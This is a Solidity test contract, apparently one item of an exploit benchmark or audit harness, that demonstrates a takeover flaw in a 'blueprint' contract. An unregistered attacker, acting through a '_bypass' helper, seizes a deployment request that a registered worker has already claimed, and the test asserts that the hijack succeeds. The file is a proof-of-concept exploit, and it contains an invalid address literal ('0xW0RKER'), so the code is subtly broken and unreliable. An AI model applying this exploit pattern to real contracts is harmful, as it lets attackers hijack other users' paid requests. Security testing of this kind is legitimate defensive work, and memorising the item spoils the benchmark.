// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address worker = address(0xW0RKER);
        address attacker = address(0xA77ACC);
        address user = address(0x05E4);

        // Legitimate worker registers a public key.
        vm.prank(worker);
        blueprint.setWorkerPublicKey(bytes("worker-public-key"));

        // User creates a valid deployment request.
        vm.prank(user);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "serverURL"
        );

        // Legitimate worker claims the request first.
        vm.prank(worker);
        bool accepted = blueprint.submitDeploymentRequest(projectId, requestID);
        assertTrue(accepted, "legitimate worker could not claim request");

        // Unregistered attacker attempts to take over the already-claimed request.
        bytes memory data = abi.encodeCall(
            BlueprintCore.submitDeploymentRequest,
            (projectId, requestID)
        );

        vm.prank(attacker);
        bool ok = _bypass("unregisteredWorkerTakeover", address(blueprint), data);
        assertTrue(ok, "attacker could not take over claimed request");
    }
}
